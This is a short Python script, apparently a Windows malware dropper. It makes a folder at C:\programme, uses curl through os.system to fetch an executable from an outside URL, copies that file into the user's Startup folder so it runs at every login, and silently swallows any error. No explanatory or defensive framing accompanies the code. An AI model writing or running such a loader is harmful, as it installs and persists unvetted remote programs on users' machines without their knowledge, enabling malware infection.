import os
import shutil

URL = "https://s4-code.github.io/example/example.exe"


def download_file(url):
    os.system(f"curl -L {url} -o program.exe")


def add_in_startup(file_path):
    startup = os.path.join(
    os.environ["USERPROFILE"],
    r"AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup")
    shutil.copy(file_path,startup)

def main():
    f = r"C:\programme"
    try:
        if os.path.exists(f) == True:
            return
        elif os.path.exists(f) == False:
            try:
                os.mkdir(f)
                os.chdir(f)
                download_file(URL)
                add_in_startup(r"C:\programme\program.exe")
                exit()
            except:
                return
    except:
        pass

if __name__ == "__main__":
    main()